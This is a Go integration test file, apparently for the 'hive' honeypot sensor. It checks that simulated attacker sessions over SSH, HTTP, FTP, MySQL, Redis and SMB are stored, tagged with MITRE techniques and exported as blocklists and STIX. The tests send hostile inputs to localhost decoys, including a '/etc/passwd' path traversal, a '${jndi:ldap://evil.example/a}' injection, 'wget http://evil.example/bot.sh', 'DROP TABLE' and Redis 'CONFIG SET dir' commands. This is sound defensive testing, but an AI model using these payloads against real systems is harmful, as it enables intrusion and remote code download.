/*
©AngelaMos | 2026
serve_test.go

Runs the complete sensor against a real PostgreSQL

A sensor without GeoIP databases tries to download them. TestMain names
a proxy that cannot exist, so no test gets any from the internet.

Without PostgreSQL every test that starts a sensor is skipped.
`just test-db` starts one in a container.

Tests:
  An empty database gets its tables, and EnsurePartitions runs every day
  Services wait for the first GeoIP databases, but not for long
  Logins, commands, uploads and locations are stored, and exports are complete
  A flood, a stalled database or a silent Redis does not hold up the rest
  A shutdown stores what is still in the queues
  Processed events reach the Redis stream and the live feed

Connects to:
  serve.go - the code under test
  database.go, geoip.go, service.go (testkit) - databases, locations, ports
*/

package cli

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/textproto"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"testing/synctest"
	"time"

	"github.com/jackc/pgx/v5"
	"github.com/jackc/pgx/v5/pgxpool"
	"github.com/rs/zerolog"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"golang.org/x/crypto/ssh"
	"nhooyr.io/websocket"

	"github.com/CarterPerez-dev/hive/internal/config"
	"github.com/CarterPerez-dev/hive/internal/event"
	"github.com/CarterPerez-dev/hive/internal/intel"
	"github.com/CarterPerez-dev/hive/internal/redisd"
	"github.com/CarterPerez-dev/hive/internal/sshd"
	"github.com/CarterPerez-dev/hive/internal/store"
	"github.com/CarterPerez-dev/hive/internal/testkit"
	"github.com/CarterPerez-dev/hive/pkg/types"
)

const (
	sshClient    = "SSH-2.0-paramiko_3.4.0"
	missingProxy = "http://127.0.0.1:0"

	storedEvents   = `SELECT count(*) FROM events`
	storedCommands = `
		SELECT count(*) FROM events WHERE event_type = 'command.input'`
	endedSessions = `
		SELECT count(*) FROM sessions WHERE ended_at IS NOT NULL`
	attackerEvents = `
		SELECT COALESCE(sum(total_events), 0) FROM attackers`
)

var sharedDir string

func TestMain(m *testing.M) {
	if err := os.Setenv("HTTPS_PROXY", missingProxy); err != nil {
		panic(err)
	}
	os.Exit(runWithSharedDir(m))
}

func runWithSharedDir(m *testing.M) int {
	dir, err := os.MkdirTemp("", "hive-test-")
	if err != nil {
		panic(err)
	}
	defer func() { _ = os.RemoveAll(dir) }()

	sharedDir = dir
	return m.Run()
}

type sensor struct {
	t       *testing.T
	dsn     string
	db      *pgxpool.Pool
	ports   map[string]int
	hostkey ssh.PublicKey
	stop    func() error
}

type page[T any] struct {
	Data  []T   `json:"data"`
	Total int64 `json:"total"`
}

type credentialCount struct {
	Value, Username, Password string
	Count                     int
}

func startSensor(t *testing.T) *sensor {
	t.Helper()

	s := newSensor(t)
	s.start()
	return s
}

func newSensor(t *testing.T) *sensor {
	t.Helper()

	dsn := testkit.EmptyDatabase(t)
	dir := t.TempDir()
	s := &sensor{t: t, dsn: dsn, ports: make(map[string]int)}
	for _, name := range []string{
		"SSH", "HTTP", "FTP", "SMB", "MYSQL", "REDIS", "API",
	} {
		s.ports[name] = testkit.FreePort(t)
		t.Setenv(
			"HIVE_"+name+"_PORT", strconv.Itoa(s.ports[name]),
		)
	}
	hostkeyPath := filepath.Join(sharedDir, "hostkey")
	hostkeys, err := sshd.LoadOrGenerateHostKeys(hostkeyPath)
	require.NoError(t, err)
	s.hostkey = hostkeys[len(hostkeys)-1].PublicKey()
	t.Setenv("HIVE_SSH_HOSTKEY_PATH", hostkeyPath)
	t.Setenv("HIVE_FTP_PASSIVE_PORTS", "0")
	t.Setenv("HIVE_DATABASE_URL", dsn)
	t.Setenv("HIVE_REPLAY_DIR", filepath.Join(dir, "replays"))
	t.Setenv("HIVE_GEOIP_DIR", testkit.GeoIPDir(t))
	t.Setenv("HIVE_LOG_LEVEL", "error")
	flagConfig = filepath.Join(dir, "none.yaml")

	pool, err := pgxpool.New(context.Background(), dsn)
	require.NoError(t, err)
	t.Cleanup(pool.Close)
	s.db = pool
	return s
}

func (s *sensor) start() {
	s.t.Helper()

	ctx, cancel := context.WithCancel(context.Background())
	stopped := make(chan error, 1)
	go func() { stopped <- runServe(ctx) }()
	s.stop = sync.OnceValue(func() error {
		cancel()
		return <-stopped
	})
	s.t.Cleanup(func() { assert.NoError(s.t, s.stop()) })

	for deadline := time.Now().Add(testkit.Timeout); ; {
		resp, err := http.Get(s.url("/api/health"))
		if err == nil {
			require.NoError(s.t, resp.Body.Close())
			return
		}

		select {
		case err := <-stopped:
			stopped <- err
			require.NoError(s.t, err, "serve ended early")
		case <-time.After(testkit.Tick):
			require.True(s.t, time.Now().Before(deadline), "no API")
		}
	}
}

func (s *sensor) url(path string) string {
	return fmt.Sprintf(
		"http://127.0.0.1:%d%s", s.ports["API"], path,
	)
}

func (s *sensor) download(path string) string {
	s.t.Helper()

	resp, err := http.Get(s.url(path))
	require.NoError(s.t, err)
	defer func() { _ = resp.Body.Close() }()
	body, err := io.ReadAll(resp.Body)
	require.NoError(s.t, err)
	require.Equal(s.t, http.StatusOK, resp.StatusCode, string(body))
	return string(body)
}

func (s *sensor) get(path string, out any) {
	s.t.Helper()

	body := s.download(path)
	require.NoError(s.t, json.Unmarshal([]byte(body), out), body)
}

func (s *sensor) address(service string) string {
	return fmt.Sprintf("127.0.0.1:%d", s.ports[service])
}

func (s *sensor) dial(service string) net.Conn {
	s.t.Helper()
	return testkit.Dial(s.t, s.address(service))
}

func (s *sensor) ssh(username, password string, commands ...string) {
	s.t.Helper()

	conn := s.dial("SSH")
	transport, chans, reqs, err := ssh.NewClientConn(
		conn, conn.RemoteAddr().String(),
		&ssh.ClientConfig{
			User:              username,
			Auth:              []ssh.AuthMethod{ssh.Password(password)},
			HostKeyAlgorithms: []string{s.hostkey.Type()},
			HostKeyCallback:   ssh.FixedHostKey(s.hostkey),
			ClientVersion:     sshClient,
		},
	)
	require.NoError(s.t, err)

	client := ssh.NewClient(transport, chans, reqs)
	for _, command := range commands {
		sess, err := client.NewSession()
		require.NoError(s.t, err)
		err = sess.Run(command)
		var failed *ssh.ExitError
		if !errors.As(err, &failed) {
			require.NoError(s.t, err)
		}
	}
	require.NoError(s.t, client.Close())
}

func (s *sensor) openFTP() *textproto.Conn {
	s.t.Helper()

	control := textproto.NewConn(s.dial("FTP"))
	_, _, err := control.ReadResponse(220)
	require.NoError(s.t, err)
	return control
}

func (s *sensor) exchange(
	control *textproto.Conn, code int, command string,
) string {
	s.t.Helper()

	_, err := control.Cmd("%s", command)
	require.NoError(s.t, err)
	_, reply, err := control.ReadResponse(code)
	require.NoError(s.t, err, command)
	return reply
}

func (s *sensor) ftp(commands ...string) {
	s.t.Helper()

	control := s.openFTP()
	for _, command := range commands {
		s.exchange(control, 0, command)
	}
	require.NoError(s.t, control.Close())
}

func (s *sensor) mysql(queries ...string) {
	s.t.Helper()

	conn := s.dial("MYSQL")
	readPacket := func() {
		header := make([]byte, 4)
		_, err := io.ReadFull(conn, header)
		require.NoError(s.t, err)
		size := int(header[0]) | int(header[1])<<8
		_, err = io.CopyN(io.Discard, conn, int64(size))
		require.NoError(s.t, err)
	}
	exchange := func(seq byte, payload []byte) {
		size := len(payload)
		_, err := conn.Write(append(
			[]byte{byte(size), byte(size >> 8), 0, seq}, payload...,
		))
		require.NoError(s.t, err)
		readPacket()
	}

	readPacket()
	scrambled := string([]byte{20}) + strings.Repeat("x", 20)
	exchange(1, append(make([]byte, 32), "root\x00"+scrambled...))
	for _, query := range queries {
		exchange(0, append([]byte{0x03}, query...))
	}
	require.NoError(s.t, conn.Close())
}

func (s *sensor) browse(userAgent string) {
	s.t.Helper()

	s.http("GET / HTTP/1.1\r\nHost: shop.example\r\n" +
		"User-Agent: " + userAgent + "\r\nConnection: close\r\n\r\n")
}

func (s *sensor) http(request string) {
	s.t.Helper()

	conn := s.dial("HTTP")
	_, err := io.WriteString(conn, request)
	require.NoError(s.t, err)
	_, err = io.Copy(io.Discard, conn)
	require.NoError(s.t, err)
}

func (s *sensor) redis(command string) {
	s.t.Helper()

	conn := s.dial("REDIS")
	_, err := io.WriteString(conn, command+"\r\nQUIT\r\n")
	require.NoError(s.t, err)
	_, err = io.Copy(io.Discard, conn)
	require.NoError(s.t, err)
}

func (s *sensor) countRows(query string, args ...any) int {
	s.t.Helper()

	var count int
	require.NoError(s.t, s.db.QueryRow(
		context.Background(), query, args...,
	).Scan(&count))
	return count
}

func (s *sensor) awaitRows(want int, query string) {
	s.t.Helper()

	require.Eventually(s.t, func() bool {
		return s.countRows(query) == want
	}, testkit.Timeout, testkit.Tick, "%s never counted %d", query, want)
}

func TestServePreparesAnEmptyDatabase(t *testing.T) {
	s := startSensor(t)

	var health struct {
		Data struct{ Status, Sensor string } `json:"data"`
	}
	s.get("/api/health", &health)
	assert.Equal(t, "ok", health.Data.Status)
	assert.Equal(t, 1, s.countRows(
		`SELECT count(*) FROM sensors WHERE id = $1`, health.Data.Sensor,
	))
	assert.Contains(t, testkit.Stacks(), "cli.keepPartitions(",
		"the tables need partitions for later months, too",
	)
	assert.Equal(t, 2, strings.Count(
		testkit.Stacks(), "event.(*Bus).ReportDrops(",
	), "events can be lost before and after they are enriched")
	assert.Contains(t, testkit.Stacks(), "geo.(*Lookup).KeepCurrent(",
		"the GeoIP databases would never be downloaded",
	)

	for _, path := range []string{
		"/api/events", "/api/sessions", "/api/attackers", "/api/iocs",
	} {
		assert.JSONEq(t,
			`{"data": [], "total": 0, "limit": 50, "offset": 0}`,
			s.download(path), path,
		)
	}
	for _, path := range []string{"/api/sessions/1", "/api/attackers/1"} {
		resp, err := http.Get(s.url(path))
		require.NoError(t, err)
		require.NoError(t, resp.Body.Close())
		assert.Equal(t, http.StatusNotFound, resp.StatusCode, path)
	}
}

type unreachableTables struct {
	attempts []time.Time
}

func (u *unreachableTables) EnsurePartitions(
	_ context.Context, now time.Time,
) error {
	u.attempts = append(u.attempts, now)
	return errors.New("connection refused")
}

func TestPartitionsAreCreatedEveryDay(t *testing.T) {
	const day = 24 * time.Hour

	synctest.Test(t, func(t *testing.T) {
		var log bytes.Buffer
		var tables unreachableTables
		started := time.Now()
		go keepPartitions(t.Context(), &tables, zerolog.New(&log))

		time.Sleep(3 * day)
		synctest.Wait()
		assert.Equal(t, []time.Time{
			started.Add(day), started.Add(2 * day), started.Add(3 * day),
		}, tables.attempts)
		assert.Equal(t, 3,
			strings.Count(log.String(), "connection refused"),
		)
	})
}

type serviceFunc func()

func (serviceFunc) Name() string {
	return "test"
}

func (f serviceFunc) Start(context.Context) error {
	f()
	return nil
}

func TestServicesWaitForLocationsButNotForLong(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		var log bytes.Buffer
		logger := zerolog.New(&log).Level(zerolog.WarnLevel)
		startsAfter := func(
			ctx context.Context, geoReady <-chan struct{},
		) (wait time.Duration) {
			begin := time.Now()
			service := serviceFunc(func() { wait = time.Since(begin) })
			require.NoError(t, runServices(
				ctx, []types.Service{service}, geoReady, &logger,
			))
			return wait
		}

		soon, never := make(chan struct{}), make(chan struct{})
		time.AfterFunc(5*time.Second, func() { close(soon) })
		assert.Equal(t, 5*time.Second, startsAfter(t.Context(), soon))
		assert.Empty(t, log.String())

		assert.Equal(t,
			config.DefaultGeoIPStartupWait,
			startsAfter(t.Context(), never),
		)
		assert.Contains(t, log.String(), "starting without it")

		stopping, stop := context.WithCancel(t.Context())
		stop()
		assert.Zero(t, startsAfter(stopping, never))
	})
}

func TestLocationsReachTheDashboard(t *testing.T) {
	s := startSensor(t)

	s.ftp("USER anonymous")
	s.awaitRows(3, attackerEvents)

	var attackers page[struct{ Geo types.GeoInfo }]
	s.get("/api/attackers", &attackers)
	require.Len(t, attackers.Data, 1)
	assert.Equal(t, testkit.Loopback, attackers.Data[0].Geo)
	assert.JSONEq(t,
		`{"data": {"SE": 3}}`, s.download("/api/stats/countries"),
	)
	credits := s.download("/api/geo/credits")
	assert.Contains(t, credits, "DB-IP")
	assert.NotContains(t, credits, "MaxMind")
}

func maxMindDir(t *testing.T) string {
	t.Helper()

	dir := testkit.GeoIPDir(t)
	for dbip, maxMind := range map[string]string{
		config.DBIPCity: config.MaxMindCity,
		config.DBIPASN:  config.MaxMindASN,
	} {
		require.NoError(t, os.Rename(
			filepath.Join(dir, dbip+".mmdb"),
			filepath.Join(dir, maxMind+".mmdb"),
		))
	}
	return dir
}

func TestSensorWithoutDatabasesOwesNoCredit(t *testing.T) {
	s := newSensor(t)
	t.Setenv("HIVE_GEOIP_DIR", t.TempDir())
	s.start()

	s.ftp("USER anonymous")
	s.awaitRows(3, attackerEvents)
	assert.JSONEq(t,
		`{"data": {"unknown": 3}}`, s.download("/api/stats/countries"),
	)
	assert.JSONEq(t, `{"data": []}`, s.download("/api/geo/credits"))
	require.NoError(t, s.stop())

	t.Setenv("HIVE_GEOIP_DIR", maxMindDir(t))
	s.start()
	credits := s.download("/api/geo/credits")
	assert.Contains(t, credits, "MaxMind")
	assert.NotContains(t, credits, "DB-IP")
}

func TestStoredLocationsKeepTheirCredit(t *testing.T) {
	s := startSensor(t)

	s.ftp("USER anonymous")
	s.awaitRows(3, attackerEvents)
	require.NoError(t, s.stop())

	t.Setenv("HIVE_GEOIP_DIR", maxMindDir(t))
	s.start()

	assert.Contains(t,
		s.download("/api/attackers"), testkit.Loopback.City,
	)
	credits := s.download("/api/geo/credits")
	assert.Contains(t, credits, "DB-IP")
	assert.Contains(t, credits, "MaxMind")
}

func TestLoginIsStoredWithItsSession(t *testing.T) {
	s := startSensor(t)

	s.ssh("root", "toor123", "whoami", "cat /etc/passwd")
	s.awaitRows(1, endedSessions)
	s.awaitRows(1, `SELECT count(*) FROM credentials`)
	s.awaitRows(1, `
		SELECT count(*) FROM mitre_detections
		WHERE technique_id = 'T1083'`)

	var sessions page[struct {
		EndedAt       *time.Time `json:"ended_at"`
		LoginSuccess  bool       `json:"login_success"`
		Username      string     `json:"username"`
		ClientVersion string     `json:"client_version"`
		CommandCount  int        `json:"command_count"`
		Techniques    []string   `json:"mitre_techniques"`
	}]
	s.get("/api/sessions", &sessions)
	require.EqualValues(t, 1, sessions.Total)
	sess := sessions.Data[0]
	assert.NotNil(t, sess.EndedAt)
	assert.True(t, sess.LoginSuccess)
	assert.Equal(t, "root", sess.Username)
	assert.Equal(t, sshClient, sess.ClientVersion)
	assert.Equal(t, 2, sess.CommandCount)
	assert.Subset(t, sess.Techniques,
		[]string{"T1059.004", "T1078", "T1083"},
	)

	var credentials struct {
		Data struct {
			TopPairs []struct {
				Username, Password string
			} `json:"top_pairs"`
		} `json:"data"`
	}
	s.get("/api/stats/credentials", &credentials)
	require.Len(t, credentials.Data.TopPairs, 1)
	assert.Equal(t, "root", credentials.Data.TopPairs[0].Username)
	assert.Equal(t, "toor123", credentials.Data.TopPairs[0].Password)
}

func TestOnlyPasswordsThatWereSentAreCounted(t *testing.T) {
	s := startSensor(t)

	for range 3 {
		s.mysql()
	}
	s.ftp("USER anonymous", "PASS ")
	s.ftp("USER anonymous", "PASS ")
	s.ssh("root", "toor123")
	s.awaitRows(6, `SELECT count(*) FROM credentials`)

	var statistics struct {
		Data struct {
			TopUsernames []credentialCount `json:"top_usernames"`
			TopPasswords []credentialCount `json:"top_passwords"`
			TopPairs     []credentialCount `json:"top_pairs"`
		} `json:"data"`
	}
	s.get("/api/stats/credentials", &statistics)
	assert.Equal(t, []credentialCount{
		{Value: "root", Count: 4}, {Value: "anonymous", Count: 2},
	}, statistics.Data.TopUsernames)
	assert.Equal(t, []credentialCount{
		{Value: "", Count: 2}, {Value: "toor123", Count: 1},
	}, statistics.Data.TopPasswords)
	assert.Equal(t, []credentialCount{
		{Username: "anonymous", Count: 2},
		{Username: "root", Password: "toor123", Count: 1},
	}, statistics.Data.TopPairs)
}

func TestUnstorableNameDoesNotLoseTheSession(t *testing.T) {
	s := startSensor(t)

	s.ssh("ro\x00ot\xff", "p\x00w\xfe", "id")
	s.awaitRows(1, endedSessions+` AND username LIKE 'ro%ot%'`)
	s.awaitRows(1, `
		SELECT count(*) FROM credentials WHERE password LIKE 'p%w%'`)
}

func TestHostileInputIsStored(t *testing.T) {
	s := startSensor(t)

	s.http("GET /..%2f..%2fetc/passwd%00.jpg HTTP/1.1\r\n" +
		"Host: shop.example\r\nConnection: close\r\n\r\n")
	s.http("GET / HTTP/1.1\r\nHost: ${jndi:ldap://evil.example/a}\r\n\r\n")
	s.ftp("USER a\x00b")
	s.redis(`SET k "a\x00b"`)

	for _, condition := range []string{
		`service_data->>'path' = '/../../etc/passwd\x00.jpg'`,
		`service_data->>'raw' LIKE 'GET / %${jndi:%'
			AND event_type = 'request'`,
		`service_data->>'arg' = 'a\x00b'`,
		`service_data->>'raw' = 'SET k a\x00b'`,
	} {
		s.awaitRows(1, storedEvents+` WHERE `+condition)
	}
	s.awaitRows(2, `
		SELECT count(*) FROM mitre_detections
		WHERE technique_id = 'T1190'`)
}

func TestEveryEventNamesItsPorts(t *testing.T) {
	s := startSensor(t)

	s.ssh("root", "toor", "whoami")
	s.http("GET /.env HTTP/1.1\r\nHost: shop.example\r\n" +
		"User-Agent: sqlmap/1.8\r\nConnection: close\r\n\r\n")
	s.ftp("USER anonymous", "PASS guest", "QUIT")
	s.mysql("DROP TABLE wp_users")
	s.redis("CONFIG SET dir /tmp")
	smb := s.dial("SMB")
	_, err := io.WriteString(smb, "\x00\x00\x00\x04\xfeSMB")
	require.NoError(t, err)
	_, err = io.Copy(io.Discard, smb)
	require.NoError(t, err)

	perService := map[string]int{
		"SSH": 4, "HTTP": 3, "FTP": 6, "MYSQL": 4, "REDIS": 5, "SMB": 2,
	}
	total := 0
	for _, events := range perService {
		total += events
	}
	s.awaitRows(total, storedEvents)
	for service, events := range perService {
		assert.Equal(t, events, s.countRows(
			storedEvents+` WHERE service_type::text = $1
				AND dest_port = $2 AND source_port > 0`,
			strings.ToLower(service), s.ports[service],
		), service)
	}
}

func TestSessionEventsShowWhatWasTyped(t *testing.T) {
	s := startSensor(t)

	s.mysql("DROP TABLE wp_users", "SET NAMES utf8")
	s.awaitRows(1, endedSessions)
	s.awaitRows(5, storedEvents)

	var sessions page[struct{ ID string }]
	s.get("/api/sessions", &sessions)
	require.Len(t, sessions.Data, 1)

	var events page[struct {
		EventType   string            `json:"event_type"`
		ServiceData map[string]string `json:"service_data"`
	}]
	s.get("/api/sessions/"+sessions.Data[0].ID+"/events", &events)
	assert.EqualValues(t, 5, events.Total)

	var seen []string
	for _, ev := range events.Data {
		seen = append(seen, strings.TrimSpace(
			ev.EventType+" "+ev.ServiceData["query"],
		))
	}
	assert.Equal(t, []string{
		"connect",
		"login.success",
		"command.input DROP TABLE wp_users",
		"command.input SET NAMES utf8",
		"disconnect",
	}, seen)
}

func TestListsReportMoreThanOnePage(t *testing.T) {
	s := startSensor(t)

	s.ftp("USER anonymous", "NOOP", "QUIT")
	s.awaitRows(5, storedEvents)
	_, err := s.db.Exec(context.Background(), `
		INSERT INTO attackers (
			ip, country_code, country, city, latitude, longitude,
			asn, org, tool_family
		)
		SELECT '203.0.113.' || i, country_code, country, city,
			latitude, longitude, asn, org, tool_family
		FROM attackers, generate_series(1, 59) AS i`)
	require.NoError(t, err)

	var newest, next page[struct {
		ID            string
		SchemaVersion int `json:"schema_version"`
	}]
	s.get("/api/events?limit=1", &newest)
	s.get("/api/events?limit=1&offset=1", &next)
	require.Len(t, newest.Data, 1)
	require.Len(t, next.Data, 1)
	assert.NotEqual(t, newest.Data[0].ID, next.Data[0].ID)
	assert.EqualValues(t, 5, newest.Total)
	assert.Equal(t, config.SchemaVersion, newest.Data[0].SchemaVersion)

	var attackers page[struct{ IP string }]
	s.get("/api/attackers?limit=50", &attackers)
	assert.Len(t, attackers.Data, 50)
	assert.EqualValues(t, 60, attackers.Total)
}

func TestPublicSourceAppearsInEveryExport(t *testing.T) {
	s := startSensor(t)
	ctx := context.Background()

	database := config.Default().Database
	database.DSN = s.dsn
	pgStore, err := store.NewPgxStore(ctx, database)
	require.NoError(t, err)
	defer pgStore.Close()
	bus, records := event.NewBus(), event.NewBus()
	processor := event.NewProcessor(
		1, bus, event.NewBus(), records, nil, nil, zerolog.Nop(),
	)
	recorder := event.NewStorage(
		1, records, pgStore, intel.NewExtractor(), zerolog.Nop(),
	)
	const attacker = "203.0.113.77"
	bus.Publish(config.TopicConnect, &types.Event{
		ID:        "public",
		Timestamp: time.Now().UTC(),
		SourceIP:  attacker,
	})
	bus.Shutdown()
	require.NoError(t, processor.Start(ctx))
	records.Shutdown()
	require.NoError(t, recorder.Start(ctx))

	assert.Contains(t, s.download("/api/iocs"), `"total":1,`)
	for _, path := range []string{
		"/api/iocs",
		"/api/iocs/export/stix",
		"/api/iocs/export/blocklist?format=plain",
		"/api/iocs/export/blocklist?format=iptables",
		"/api/iocs/export/blocklist?format=nginx",
		"/api/iocs/export/blocklist?format=csv",
	} {
		assert.Contains(t, s.download(path), attacker, path)
	}
}

func TestExportsHoldEveryIndicator(t *testing.T) {
	s := startSensor(t)

	const addresses = 1200
	_, err := s.db.Exec(context.Background(), `
		INSERT INTO iocs (type, value)
		SELECT 'ipv4', '198.51.' || i / 256 || '.' || i % 256
		FROM generate_series(1, $1::int) AS i
		UNION ALL VALUES ('url'::ioc_type, 'http://evil.example/')`,
		addresses,
	)
	require.NoError(t, err)

	assert.Contains(t, s.download("/api/iocs/export/blocklist"),
		fmt.Sprintf("# Entries: %d\n", addresses),
	)

	var bundle struct {
		Objects []struct{ Type, Pattern string } `json:"objects"`
	}
	s.get("/api/iocs/export/stix", &bundle)
	assert.Len(t, bundle.Objects, 1+addresses+1)
	assert.Equal(t, "identity", bundle.Objects[0].Type)
}

func TestIntelligenceIsStored(t *testing.T) {
	s := startSensor(t)
	awaitTool := func(name string) {
		t.Helper()
		s.awaitRows(1, `
			SELECT count(*) FROM attackers
			WHERE tool_family = '`+name+`'`)
	}

	s.ssh("root", "toor", "wget http://evil.example/bot.sh")
	awaitTool("paramiko")
	s.browse("sqlmap/1.8#stable (https://sqlmap.org)")
	awaitTool("sqlmap")
	s.browse("Mozilla/5.0")
	s.awaitRows(3, endedSessions)
	s.awaitRows(3, `SELECT sum(total_sessions) FROM attackers`)
	awaitTool("sqlmap")

	rows, err := s.db.Query(context.Background(), `
		SELECT type || ' ' || value FROM iocs ORDER BY 1`)
	require.NoError(t, err)
	indicators, err := pgx.CollectRows(rows, pgx.RowTo[string])
	require.NoError(t, err)
	assert.Equal(t, []string{
		"domain evil.example",
		"url http://evil.example/bot.sh",
		"user-agent sqlmap/1.8#stable (https://sqlmap.org)",
	}, indicators)
}

func TestUploadIsStoredWithItsContent(t *testing.T) {
	s := startSensor(t)
	content := []byte("\x7fELF\x00\xff not really")

	control := s.openFTP()
	s.exchange(control, 331, "USER anonymous")
	s.exchange(control, 230, "PASS guest")
	reply := s.exchange(control, 229, "EPSV")
	var port int
	_, err := fmt.Sscanf(
		reply, "Entering Extended Passive Mode (|||%d|)", &port,
	)
	require.NoError(t, err, reply)

	data := testkit.Dial(t, fmt.Sprintf("127.0.0.1:%d", port))
	s.exchange(control, 150, "STOR bot.elf")
	_, err = data.Write(content)
	require.NoError(t, err)
	require.NoError(t, data.Close())
	_, _, err = control.ReadResponse(226)
	require.NoError(t, err)

	s.awaitRows(1, `SELECT count(*) FROM captured_files`)
	var name, hash string
	var stored []byte
	require.NoError(t, s.db.QueryRow(context.Background(),
		`SELECT filename, sha256, content FROM captured_files`,
	).Scan(&name, &hash, &stored))
	assert.Equal(t, "bot.elf", name)
	assert.Equal(t, fmt.Sprintf("%x", sha256.Sum256(content)), hash)
	assert.Equal(t, content, stored)
	assert.Contains(t, s.download("/api/events"), hash)
}

func TestWebAndRedisLoginsCountAsBruteForce(t *testing.T) {
	s := startSensor(t)

	for i := range 4 {
		form := fmt.Sprintf("log=admin&pwd=guess%d", i)
		s.http(fmt.Sprintf(
			"POST /wp-login.php HTTP/1.1\r\nHost: shop.example\r\n"+
				"Content-Type: application/x-www-form-urlencoded\r\n"+
				"Content-Length: %d\r\nConnection: close\r\n\r\n%s",
			len(form), form,
		))
	}
	s.awaitRows(4, `
		SELECT count(*) FROM credentials
		WHERE username = 'admin' AND password LIKE 'guess%'`)

	s.redis("AUTH redispass")
	s.awaitRows(1, `
		SELECT count(*) FROM credentials WHERE password = 'redispass'`)
	s.awaitRows(1, `
		SELECT count(*) FROM mitre_detections
		WHERE technique_id = 'T1110'`)
}

func TestStalledDatabaseDoesNotDelayGreetings(t *testing.T) {
	s := startSensor(t)
	ctx := context.Background()

	stall, err := s.db.Begin(ctx)
	require.NoError(t, err)
	defer func() { _ = stall.Rollback(ctx) }()
	_, err = stall.Exec(ctx, `LOCK TABLE sessions`)
	require.NoError(t, err)

	for _, service := range []string{"SSH", "FTP", "MYSQL", "REDIS"} {
		conn := s.dial(service)
		if service == "REDIS" {
			_, err := io.WriteString(conn, "PING\r\n")
			require.NoError(t, err)
		}
		_, err := io.ReadFull(conn, make([]byte, 1))
		require.NoError(t, err, "%s did not answer", service)
	}

	require.NoError(t, stall.Rollback(ctx))
	s.awaitRows(4, `SELECT count(*) FROM sessions`)
}

func TestFloodDoesNotHideOtherClients(t *testing.T) {
	s := startSensor(t)

	dialer := net.Dialer{
		LocalAddr: &net.TCPAddr{IP: net.IPv4(127, 0, 0, 2)},
	}
	flood, err := dialer.Dial("tcp", s.address("REDIS"))
	if err != nil {
		t.Skip("needs a second loopback address")
	}
	started := time.Now()
	var flooding sync.WaitGroup
	defer flooding.Wait()
	defer func() { _ = flood.Close() }()
	flooding.Go(func() { _, _ = io.Copy(io.Discard, flood) })
	flooding.Go(func() {
		pings := []byte(strings.Repeat("PING\r\n", 1000))
		for {
			if _, err := flood.Write(pings); err != nil {
				return
			}
		}
	})
	const pings = storedCommands + ` AND service_type = 'redis'`
	require.Eventually(t, func() bool {
		return s.countRows(pings) >= config.DefaultEventBurst
	}, testkit.Timeout, testkit.Tick)

	const logins = 8
	for range logins {
		s.ssh("root", "hidden", "whoami")
	}
	s.awaitRows(logins, `
		SELECT count(*) FROM credentials WHERE password = 'hidden'`)
	s.awaitRows(logins, storedCommands+` AND service_type = 'ssh'`)

	seconds := 1 + int(time.Since(started).Seconds())
	assert.LessOrEqual(t, s.countRows(pings),
		config.DefaultEventBurst+config.DefaultEventRate*seconds,
	)
}

func TestShutdownStoresWhatIsLeft(t *testing.T) {
	s := startSensor(t)

	const commands = 150
	control := s.openFTP()
	for range commands {
		s.exchange(control, 200, "NOOP")
	}
	stopping := time.Now()
	require.NoError(t, s.stop())

	assert.Less(t,
		time.Since(stopping), config.DefaultShutdownTimeout/2,
		"an unreachable Redis holds up the shutdown",
	)
	assert.Equal(t, commands, s.countRows(storedCommands))
	assert.Equal(t, 1, s.countRows(endedSessions))
	assert.Equal(t, commands+2, s.countRows(storedEvents))
}

func TestScanAcrossServicesIsStoredOnce(t *testing.T) {
	s := startSensor(t)

	s.ssh("root", "toor", "uptime")
	s.browse("Mozilla/5.0")
	s.ftp("USER anonymous", "NOOP", "QUIT")
	s.mysql("SET NAMES utf8")

	s.awaitRows(4, endedSessions)
	s.awaitRows(5, storedCommands)
	s.awaitRows(4, `SELECT sum(total_sessions) FROM attackers`)
	assert.Equal(t, 1, s.countRows(`
		SELECT count(*) FROM mitre_detections
		WHERE technique_id = 'T1046'`))
}

func TestProcessedEventsReachTheRedisStream(t *testing.T) {
	h := testkit.NewHarness(t)
	h.Config.Redis.Port = testkit.FreePort(t)
	streamServer := h.Run(t, redisd.New(
		h.Config, h.Events, h.Logger, h.Tracker, h.Limiter,
	), h.Config.Redis.Port)
	received := h.Bus.Subscribe(100, config.TopicCommand)
	t.Setenv("HIVE_REDIS_URL", "redis://"+streamServer)
	s := startSensor(t)

	s.ftp("STAT bot.elf")
	for {
		var command struct{ Command, Raw string }
		require.NoError(t, json.Unmarshal(
			testkit.Next(t, received).ServiceData, &command,
		))
		if command.Command == "XADD" &&
			strings.Contains(command.Raw, "bot.elf") {
			return
		}
	}
}

func TestSilentStreamDoesNotDelayStorage(t *testing.T) {
	silent, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	defer func() { _ = silent.Close() }()
	t.Setenv("HIVE_REDIS_URL", "redis://"+silent.Addr().String())
	s := startSensor(t)

	const commands = 60
	s.ftp(slices.Repeat([]string{"NOOP"}, commands)...)
	s.awaitRows(commands, storedCommands)
}

func TestLiveFeedCarriesProcessedEvents(t *testing.T) {
	s := startSensor(t)
	ctx, cancel := context.WithTimeout(
		context.Background(), testkit.Timeout,
	)
	defer cancel()

	feed, resp, err := websocket.Dial(
		ctx, strings.Replace(s.url("/ws/events"), "http", "ws", 1), nil,
	)
	if resp != nil && resp.Body != nil {
		defer func() { _ = resp.Body.Close() }()
	}
	require.NoError(t, err)
	defer func() { _ = feed.CloseNow() }()

	const commands = 50
	s.ssh("root", "toor", slices.Repeat([]string{"id"}, commands)...)
	for received := 0; received < commands; {
		_, frame, err := feed.Read(ctx)
		require.NoError(t, err)

		var ev struct {
			EventType  string    `json:"event_type"`
			ReceivedAt time.Time `json:"received_at"`
			Tags       []string  `json:"tags"`
		}
		require.NoError(t, json.Unmarshal(frame, &ev))
		require.False(t, ev.ReceivedAt.IsZero(), string(frame))
		if ev.EventType == types.EventCommand.String() {
			require.NotEmpty(t, ev.Tags, string(frame))
			received++
		}
	}
}
